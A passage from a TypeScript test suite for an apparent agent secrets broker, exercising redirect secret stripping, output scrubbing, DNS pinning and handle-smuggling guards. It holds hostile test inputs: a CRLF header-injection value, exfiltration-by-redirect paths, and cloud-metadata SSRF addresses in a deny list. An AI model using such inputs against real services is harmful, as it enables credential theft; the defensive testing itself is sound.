      // 2. Inline URL query secret + reflected redirect query secret MUST both be stripped in strip mode
      externalCapturedUrls.length = 0;
      const stripRes = await broker.executeHttp({
        url: 'http://api.origin-a.local/redir-query-reflect?token={{pw1://api/strip_key}}',
      });
      assert.equal(stripRes.status, 200);
      assert.equal(externalCapturedUrls.length, 1);
      assert.equal(externalCapturedUrls[0], '/asset?safe=1');
      assert.equal(externalCapturedUrls[0]?.includes(stripSecret), false);
      assert.equal(stripRes.redirects[0]?.strippedCredentials, true);

      // 3. Cross-origin redirect carrying secret in target URL path MUST be blocked even in strip mode
      externalCapturedUrls.length = 0;
      await assert.rejects(
        broker.executeHttp({
          url: 'http://api.origin-a.local/redir-path-exfil?token={{pw1://api/strip_key}}',
        }),
        PolicyViolationError
      );
      assert.equal(externalCapturedUrls.length, 0);

      // 4. Secret handles in auth.headerName / auth.paramName / req.query keys MUST be rejected
      await assert.rejects(
        broker.executeHttp({
          url: 'http://api.origin-a.local/v2/done',
          auth: { type: 'header', headerName: 'X-{{pw1://api/path_key}}', secret: 'pw1://api/path_key' },
        }),
        PolicyViolationError
      );
      await assert.rejects(
        broker.executeHttp({
          url: 'http://api.origin-a.local/v2/done',
          query: { '{{pw1://api/path_key}}': '1' },
        }),
        PolicyViolationError
      );
    } finally {
      vault.close();
      await Promise.all([
        new Promise<void>((r) => originA.close(() => r())),
        new Promise<void>((r) => originB.close(() => r())),
      ]);
    }
  });

  test('35. Scrubber Pass C catches Base64 immediately after "=" (including 4-8 byte secrets & zero prefix leak) and JSON "\\/" escapes', () => {
    const scrubber = new OutputScrubber();
    const shortSecret = 's3cr3t99';
    const longSecret = 'pw1_BasicPhaseSecret_2026!';
    const slashSecret = 'sk_' + 'live_path/with/slash_9988';
    const active = [
      { alias: 'short/s', value: shortSecret },
      { alias: 'auth/basic', value: longSecret },
      { alias: 'slash/s', value: slashSecret },
    ];

    // 1. Short 8-byte secret in arbitrary username:secret Base64 right after "="
    const customBasicShort = Buffer.from(`my_custom_user:${shortSecret}`, 'utf8').toString('base64');
    const resShort = scrubber.scrub(`token=${customBasicShort}`, active);
    assert.equal(resShort.scrubbedText, 'token=[REDACTED:pw1://short/s]');
    assert.equal(resShort.redactionsCount, 1);
    assert.deepEqual(resShort.redactedAliases, ['short/s']);

    // 2. Misaligned Basic-Auth Base64 right after "=" must redact the ENTIRE token with zero unaligned prefix bytes leaked
    const phase1 = Buffer.from(`usr:${longSecret}`, 'utf8').toString('base64');
    const phase2 = Buffer.from(`u:${longSecret}`, 'utf8').toString('base64');
    const resPhases = scrubber.scrub(`Fallback=${phase1}, Alt=${phase2}`, active);
    assert.equal(
      resPhases.scrubbedText,
      'Fallback=[REDACTED:pw1://auth/basic], Alt=[REDACTED:pw1://auth/basic]'
    );

    // 3. Forward-slash JSON escape ("\/")
    const slashEscaped = slashSecret.replace(/\//g, '\\/');
    const resSlash = scrubber.scrub(`{"echo":"${slashEscaped}"}`, active);
    assert.equal(resSlash.scrubbedText, '{"echo":"[REDACTED:pw1://slash/s]"}');

    // 4. Longest-match attribution when secrets share a prefix
    const overlapRes = scrubber.scrub(
      `Basic ${Buffer.from('api:prefix_secret_long_12345').toString('base64')}`,
      [
        { alias: 'short/prefix', value: 'prefix_secret' },
        { alias: 'long/full', value: 'prefix_secret_long_12345' },
      ]
    );
    assert.equal(overlapRes.scrubbedText, 'Basic [REDACTED:pw1://long/full]');
  });

  test('36. HTTP server returns 400 on malformed DELETE percent-encoding and scrubs synchronous HTTP request errors', async () => {
    const srv = await startPasswordOneServer({
      port: 0,
      host: '127.0.0.1',
      dataPath: ':memory:',
      masterKey: 'server-hardening-test-key',
      scryptN: 1024,
    });

    try {
      // 1. Malformed percent-encoding in DELETE path -> 400 INVALID_INPUT (not 500)
      const badDelete = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'DELETE',
        path: '/v1/secrets/%E0%A4%A',
      });
      assert.equal(badDelete.status, 400);
      assert.equal(badDelete.json.error.code, 'INVALID_INPUT');

      // 2. Secret with CRLF rejected cleanly without leaking secret in error response
      const crlfSecret = 'sk_' + 'live_CrlfHeaderVal\r\nX-Injected: yes';
      srv.vault.upsertSecret({
        alias: 'crlf/test',
        value: crlfSecret,
        policy: { allowedHosts: ['127.0.0.1'], allowedTools: ['http'], allowHttp: true, allowPrivateNetwork: true },
      });
      const crlfRes = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/proxy/http',
        body: {
          url: 'http://127.0.0.1:9/v1/test',
          auth: { type: 'bearer', secret: 'pw1://crlf/test' },
        },
      });
      assert.equal(crlfRes.status, 400);
      assert.equal(crlfRes.json.error.code, 'INVALID_INPUT');
      assert.equal(crlfRes.text.includes('CrlfHeaderVal'), false);
    } finally {
      await srv.close();
    }
  });
});

describe('P0 DNS pin and handle-carrier guards', () => {
  const SECRET = 'sk_live_DnsPinPlaintext998877';

  function assertAddressDenied(address: string, allowPrivateNetwork: boolean): void {
    assert.throws(
      () => assertResolvedAddress('api.stripe.com', [{ address }], allowPrivateNetwork),
      PolicyViolationError
    );
  }

  test('37. assertResolvedAddress blocks metadata, link-local, unspecified, and multicast even when private nets are allowed', () => {
    for (const address of [
      '169.254.169.254',
      '169.254.1.1',
      '::ffff:169.254.169.254',
      '::ffff:a9fe:a9fe',
      'fd00:ec2::254',
      'fe80::1',
      'fe80::',
      'ff02::1',
      'ff00::',
      '0.0.0.0',
      '0.1.2.3',
      '::',
      '224.0.0.1',
      '239.255.255.255',
    ]) {
      assertAddressDenied(address, false);
      assertAddressDenied(address, true);
    }

    for (const address of ['10.0.0.5', '172.16.0.1', '192.168.1.9', '100.64.0.1', '127.0.0.1', '::1', 'fc00::1', 'fd00::1', '::ffff:10.0.0.5']) {
      assertAddressDenied(address, false);
      assert.deepEqual(assertResolvedAddress('api.stripe.com', [{ address }], true).address.length > 0, true);
    }

    assert.throws(
      () =>
        assertResolvedAddress(
          'api.stripe.com',
          [{ address: '1.1.1.1' }, { address: '10.0.0.5' }],
          false
        ),
      PolicyViolationError
    );
    assert.throws(
      () =>
        assertResolvedAddress(
          'api.stripe.com',
          [{ address: '8.8.8.8' }, { address: '169.254.169.254' }],
          true
        ),
      PolicyViolationError
    );
    assert.deepEqual(assertResolvedAddress('api.stripe.com', [{ address: '1.1.1.1' }, { address: '8.8.8.8' }], false), {
      address: '1.1.1.1',
      family: 4,
    });
    assert.throws(() => assertResolvedAddress('api.stripe.com', [], false), PolicyViolationError);
    assert.throws(() => assertResolvedAddress('api.stripe.com', [{ address: 'not-an-ip' }], true), PolicyViolationError);
  });

  test('38. DNS answers for an allowlisted host are pinned and denied before grant consumption', async () => {
    const cases = ['169.254.169.254', '10.0.0.5', '::ffff:169.254.169.254'];
    for (const address of cases) {
      const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'dns-pin-initial-key', scryptN: 1024 });
      try {
        vault.upsertSecret({
          alias: 'stripe/prod_key',
          value: SECRET,
          policy: { allowedHosts: ['api.stripe.com'], allowedTools: ['http'], allowHttp: true },
        });
        const grant = vault.createGrant({
          alias: 'stripe/prod_key',
          agentId: 'agent-dns',
          maxUses: 1,
          ttlSeconds: 90,
        });
        const broker = new PasswordOneBroker(vault, {
          resolveOverrides: {
            'api.stripe.com': { address: '1.1.1.1', addresses: [address] },
          },
        });
        await assert.rejects(
          broker.executeHttp({
            url: 'http://api.stripe.com/v1/charges',
            auth: { type: 'bearer', secret: 'pw1://stripe/prod_key' },
            agentId: 'agent-dns',
            grantId: grant.grantId,
          }),
          (err: unknown) => {
            assert.ok(err instanceof PolicyViolationError);
            assert.equal(err.message.includes(SECRET), false);
            assert.equal(err.message.includes(address), false);
            return true;
          }
        );
        const grantAfter = vault.validateGrant({
          grantId: grant.grantId,
          alias: 'stripe/prod_key',
          agentId: 'agent-dns',
          tool: 'http',
          targetHost: 'api.stripe.com',
        });
        assert.equal(grantAfter.usedCount, 0);
        const audit = JSON.stringify(vault.listAuditLogs(20));
        assert.equal(audit.includes(address), true);
        assert.equal(audit.includes(SECRET), false);
        assert.equal(audit.includes('"decision":"DENY"') || audit.includes('DENY'), true);
        assert.equal(vault.verifyAuditChain().valid, true);
      } finally {
        vault.close();
      }
    }
  });

  test('39. allowPrivateNetwork permits loopback and RFC1918 but never cloud metadata', async () => {
    const upstream = createServer((_req: IncomingMessage, res: ServerResponse) => {
      res.writeHead(200, { 'content-type': 'text/plain' });
      res.end('public-ok');
    });
    await new Promise<void>((resolve) => upstream.listen(0, '127.0.0.1', resolve));
    const port = (upstream.address() as AddressInfo).port;
    const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'dns-pin-allow-key', scryptN: 1024 });
    try {
      vault.upsertSecret({
        alias: 'stripe/prod_key',
        value: SECRET,
        policy: {
          allowedHosts: ['api.stripe.com'],
          allowedTools: ['http'],
          allowHttp: true,
          allowPrivateNetwork: true,
        },
      });
      const broker = new PasswordOneBroker(vault, {
        resolveOverrides: { 'api.stripe.com': { address: '127.0.0.1', port } },
      });
      const ok = await broker.executeHttp({
        url: 'http://api.stripe.com/v1/charges',
        auth: { type: 'bearer', secret: 'pw1://stripe/prod_key' },
      });
      assert.equal(ok.status, 200);
      assert.equal(ok.body.includes(SECRET), false);
      assert.equal(JSON.stringify(ok).includes(SECRET), false);
      const allowAudit = JSON.stringify(vault.listAuditLogs(10));
      assert.equal(allowAudit.includes('127.0.0.1'), true);
      assert.equal(allowAudit.includes(SECRET), false);

      const metadataBroker = new PasswordOneBroker(vault, {
        resolveOverrides: { 'api.stripe.com': { address: '169.254.169.254' } },
      });
      const grant = vault.createGrant({
        alias: 'stripe/prod_key',
        agentId: 'agent-meta',
        maxUses: 1,
        ttlSeconds: 90,
      });
      await assert.rejects(
        metadataBroker.executeHttp({
          url: 'http://api.stripe.com/latest',
          auth: { type: 'bearer', secret: 'pw1://stripe/prod_key' },
          agentId: 'agent-meta',
          grantId: grant.grantId,
        }),
        (err: unknown) => err instanceof PolicyViolationError && !err.message.includes(SECRET) && !err.message.includes('169.254.169.254')
      );
      assert.equal(
        vault.validateGrant({
          grantId: grant.grantId,
          alias: 'stripe/prod_key',
          agentId: 'agent-meta',
          tool: 'http',
          targetHost: 'api.stripe.com',
        }).usedCount,
        0
      );

      const rfcBroker = new PasswordOneBroker(vault, {
        resolveOverrides: { 'api.stripe.com': { address: '10.0.0.5' } },
      });
      const rfcGrant = vault.createGrant({
        alias: 'stripe/prod_key',
        agentId: 'agent-rfc',
        maxUses: 2,
        ttlSeconds: 90,
      });
      try {
        await rfcBroker.executeHttp({
          url: 'http://api.stripe.com/v1/charges',
          auth: { type: 'bearer', secret: 'pw1://stripe/prod_key' },
          agentId: 'agent-rfc',
          grantId: rfcGrant.grantId,
          timeoutMs: 400,
        });
      } catch (err) {
        assert.equal(err instanceof PolicyViolationError, false);
        assert.equal(err instanceof Error && err.message.includes(SECRET), false);
      }
      assert.equal(
        vault.validateGrant({
          grantId: rfcGrant.grantId,
          alias: 'stripe/prod_key',
          agentId: 'agent-rfc',
          tool: 'http',
          targetHost: 'api.stripe.com',
        }).usedCount,
        1
      );
      assert.equal(vault.verifyAuditChain().valid, true);
    } finally {
      vault.close();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });

  test('40. Redirects re-check every hop and deny private or metadata addresses', async () => {
    const upstream = createServer((req: IncomingMessage, res: ServerResponse) => {
      const path = req.url ?? '/';
      const location = path.startsWith('/to-mapped')
        ? 'http://mapped.rebind.test/latest'
        : path.startsWith('/to-ec2')
          ? 'http://ec2.rebind.test/latest'
          : path.startsWith('/to-lan')
            ? 'http://lan.rebind.test/latest'
            : 'http://metadata.rebind.test/latest';
      res.writeHead(302, { Location: location });
      res.end();
    });
    await new Promise<void>((resolve) => upstream.listen(0, '127.0.0.1', resolve));
    const port = (upstream.address() as AddressInfo).port;
    const allowedHosts = ['api.stripe.com', 'metadata.rebind.test', 'mapped.rebind.test', 'ec2.rebind.test', 'lan.rebind.test', '10.0.0.5'];
    const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'dns-pin-redirect-key', scryptN: 1024 });
    try {
      vault.upsertSecret({
        alias: 'stripe/prod_key',
        value: SECRET,
        policy: {
          allowedHosts,
          allowedTools: ['http'],
          allowHttp: true,
          allowPrivateNetwork: true,
          crossOriginRedirect: 'strip',
        },
      });
      const broker = new PasswordOneBroker(vault, {
        resolveOverrides: {
          'api.stripe.com': { address: '127.0.0.1', port },
          'metadata.rebind.test': { address: '169.254.169.254' },
          'mapped.rebind.test': { address: '::ffff:169.254.169.254' },
          'ec2.rebind.test': { address: 'fd00:ec2::254' },
          'lan.rebind.test': { address: '10.0.0.5' },
        },
      });

      for (const path of ['/to-meta', '/to-mapped', '/to-ec2']) {
        await assert.rejects(
          broker.executeHttp({
            url: `http://api.stripe.com${path}`,
            auth: { type: 'bearer', secret: 'pw1://stripe/prod_key' },
          }),
          (err: unknown) => {
            assert.ok(err instanceof PolicyViolationError);
            assert.equal(err.message.includes(SECRET), false);
            assert.equal(err.message.includes('169.254.169.254'), false);
            assert.equal(err.message.includes('fd00:ec2::254'), false);
            return true;
          }
        );
      }
      const deniedAudit = JSON.stringify(vault.listAuditLogs(30));
      assert.equal(deniedAudit.includes('169.254.169.254'), true);
      assert.equal(deniedAudit.includes('::ffff:169.254.169.254'), true);
      assert.equal(deniedAudit.includes('fd00:ec2::254'), true);
      assert.equal(deniedAudit.includes(SECRET), false);

      let lanDenied = false;
      try {
        await broker.executeHttp({
          url: 'http://api.stripe.com/to-lan',
          auth: { type: 'bearer', secret: 'pw1://stripe/prod_key' },
          timeoutMs: 400,
        });
      } catch (err) {
        lanDenied = err instanceof PolicyViolationError && err.message.includes('not permitted');
        assert.equal(err instanceof Error && err.message.includes(SECRET), false);
      }
      assert.equal(lanDenied, false);

      vault.upsertSecret({
        alias: 'stripe/locked',
        value: SECRET,
        policy: {
          allowedHosts,
          allowedTools: ['http'],
          allowHttp: true,
          allowPrivateNetwork: false,
          crossOriginRedirect: 'strip',
        },
      });
      const locked = new PasswordOneBroker(vault, {
        resolveOverrides: {
          'api.stripe.com': { address: '1.1.1.1' },
          'lan.rebind.test': { address: '10.0.0.5' },
          '10.0.0.5': { address: '10.0.0.5' },
        },
      });
      await assert.rejects(
        locked.executeHttp({
          url: 'http://10.0.0.5/latest',
          auth: { type: 'bearer', secret: 'pw1://stripe/locked' },
          timeoutMs: 400,
        }),
        (err: unknown) => err instanceof PolicyViolationError && !String((err as Error).message).includes(SECRET)
      );
      const lockedAudit = JSON.stringify(vault.listAuditLogs(10));
      assert.equal(lockedAudit.includes('10.0.0.5'), true);
      assert.equal(vault.verifyAuditChain().valid, true);
    } finally {
      vault.close();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });

  test('41. Handles are rejected outside broker tools and proxy/scrub endpoints without consuming grants', async () => {
    const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'handle-guard-key', scryptN: 1024 });
    const broker = new PasswordOneBroker(vault);
    const dispatcher = new PasswordOneMcpDispatcher(vault, broker);
    const srv = await startPasswordOneServer({
      port: 0,
      host: '127.0.0.1',
      dataPath: ':memory:',
      masterKey: 'handle-guard-http-key',
      scryptN: 1024,
    });
    try {
      vault.upsertSecret({
        alias: 'stripe/prod_key',
        value: SECRET,
        policy: { allowedHosts: ['api.stripe.com'], allowedTools: ['http'] },
      });
      const grant = vault.createGrant({
        alias: 'stripe/prod_key',
        agentId: 'agent-mcp',
        maxUses: 1,
        ttlSeconds: 90,
      });
      const denied = await dispatcher.handleMessage({
        jsonrpc: '2.0',
        id: 41,
        method: 'tools/call',
        params: {
          name: 'pw1_list_handles',
          arguments: { note: 'pw1://stripe/prod_key', nested: ['{{pw1://stripe/prod_key}}'] },
        },
      });
      assert.equal(denied?.error?.code, -32602);
      assert.equal(denied?.result, undefined);
      assert.equal(JSON.stringify(denied).includes(SECRET), false);
      assert.equal(
        vault.validateGrant({
          grantId: grant.grantId,
          alias: 'stripe/prod_key',
          agentId: 'agent-mcp',
          tool: 'http',
          targetHost: 'api.stripe.com',
        }).usedCount,
        0
      );
      const mcpAudit = vault.listAuditLogs(10);
      assert.equal(mcpAudit.some((entry) => entry.decision === 'DENY' && entry.action === 'MCP_DENY'), true);

      const scrub = await dispatcher.handleMessage({
        jsonrpc: '2.0',
        id: 42,
        method: 'tools/call',
        params: { name: 'pw1_scrub_output', arguments: { text: 'token pw1://stripe/prod_key' } },
      });
      assert.equal(scrub?.error, undefined);

      srv.vault.upsertSecret({
        alias: 'stripe/prod_key',
        value: SECRET,
        policy: { allowedHosts: ['api.stripe.com'], allowedTools: ['http'], allowHttp: true },
      });
      const httpGrant = srv.vault.createGrant({
        alias: 'stripe/prod_key',
        agentId: 'agent-http',
        maxUses: 1,
        ttlSeconds: 90,
      });
      const badGrant = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/grants',
        body: { alias: 'stripe/prod_key', agentId: 'pw1://stripe/prod_key', ttlSeconds: 30 },
      });
      assert.equal(badGrant.status, 403);
      assert.equal(badGrant.text.includes(SECRET), false);
      const badSecret = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/secrets',
        body: {
          alias: 'evil/new',
          value: 'should_not_store',
          description: 'leak {{pw1://stripe/prod_key}}',
          policy: { allowedHosts: ['api.stripe.com'], allowedTools: ['http'] },
        },
      });
      assert.equal(badSecret.status, 403);
      assert.equal(badSecret.text.includes(SECRET), false);
      assert.equal(srv.vault.listSecrets().some((item) => item.alias === 'evil/new'), false);
      const badBench = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/benchmark',
        body: { microIterations: 1, note: 'pw1://stripe/prod_key' },
      });
      assert.equal(badBench.status, 403);
      assert.equal(badBench.text.includes(SECRET), false);
      assert.equal(
        srv.vault.validateGrant({
          grantId: httpGrant.grantId,
          alias: 'stripe/prod_key',
          agentId: 'agent-http',
          tool: 'http',
          targetHost: 'api.stripe.com',
        }).usedCount,
        0
      );
      const httpAudit = JSON.stringify(srv.vault.listAuditLogs(20));
      assert.equal(httpAudit.includes('"decision":"DENY"') || httpAudit.includes('DENY'), true);
      assert.equal(httpAudit.includes(SECRET), false);
      assert.equal(vault.verifyAuditChain().valid, true);
      assert.equal(srv.vault.verifyAuditChain().valid, true);
    } finally {
      vault.close();
      await srv.close();
    }
  });

  test('42. Legacy vault rows without allowPrivateNetwork still decrypt and default to deny', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'pw1-legacy-policy-'));
    const dbPath = join(dir, 'legacy.sqlite');
    const masterKey = 'legacy-policy-master-key';
    try {
      const created = new PasswordOneVault({ dbPath, masterKey, scryptN: 1024 });
      const normalized = normalizePolicy({
        allowedHosts: ['api.stripe.com'],
        allowedTools: ['http'],
        allowHttp: true,
      });
      created.upsertSecret({
        alias: 'stripe/legacy',
        value: SECRET,
        policy: normalized,
      });
      const meta = created.getSecretMetadata('stripe/legacy');
      created.close();

      const { allowPrivateNetwork: _omit, ...legacyPolicy } = normalized;
      const legacyHash = computePolicyHash(legacyPolicy);
      const raw = new DatabaseSync(dbPath);
      const saltRow = raw.prepare(`SELECT value FROM vault_meta WHERE key = 'vault_salt'`).get() as { value: string };
      const kek = deriveKek(masterKey, Buffer.from(saltRow.value, 'base64'), 1024);
      const envelope = encryptSecretEnvelope({
        kek,
        secretId: meta.id,
        alias: 'stripe/legacy',
        version: meta.version,
        policyHash: legacyHash,
        plaintext: SECRET,
      });
      kek.fill(0);
      raw
        .prepare(
          `UPDATE secrets
           SET policy_hash = ?, dek_salt = ?, iv = ?, ciphertext = ?, auth_tag = ?, allow_private_network = NULL
           WHERE alias = ?`
        )
        .run(legacyHash, envelope.dekSalt, envelope.iv, envelope.ciphertext, envelope.authTag, 'stripe/legacy');
      raw.close();

      const reopened = new PasswordOneVault({ dbPath, masterKey, scryptN: 1024 });
      try {
        assert.equal(reopened.getSecretMetadata('stripe/legacy').policy.allowPrivateNetwork, undefined);
        assert.equal(reopened.resolveSecretForBroker('stripe/legacy').plaintext, SECRET);
        const broker = new PasswordOneBroker(reopened, {
          resolveOverrides: { 'api.stripe.com': { address: '10.0.0.5' } },
        });
        await assert.rejects(
          broker.executeHttp({
            url: 'http://api.stripe.com/v1/charges',
            auth: { type: 'bearer', secret: 'pw1://stripe/legacy' },
          }),
          (err: unknown) => err instanceof PolicyViolationError && !err.message.includes(SECRET)
        );
      } finally {
        reopened.close();
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
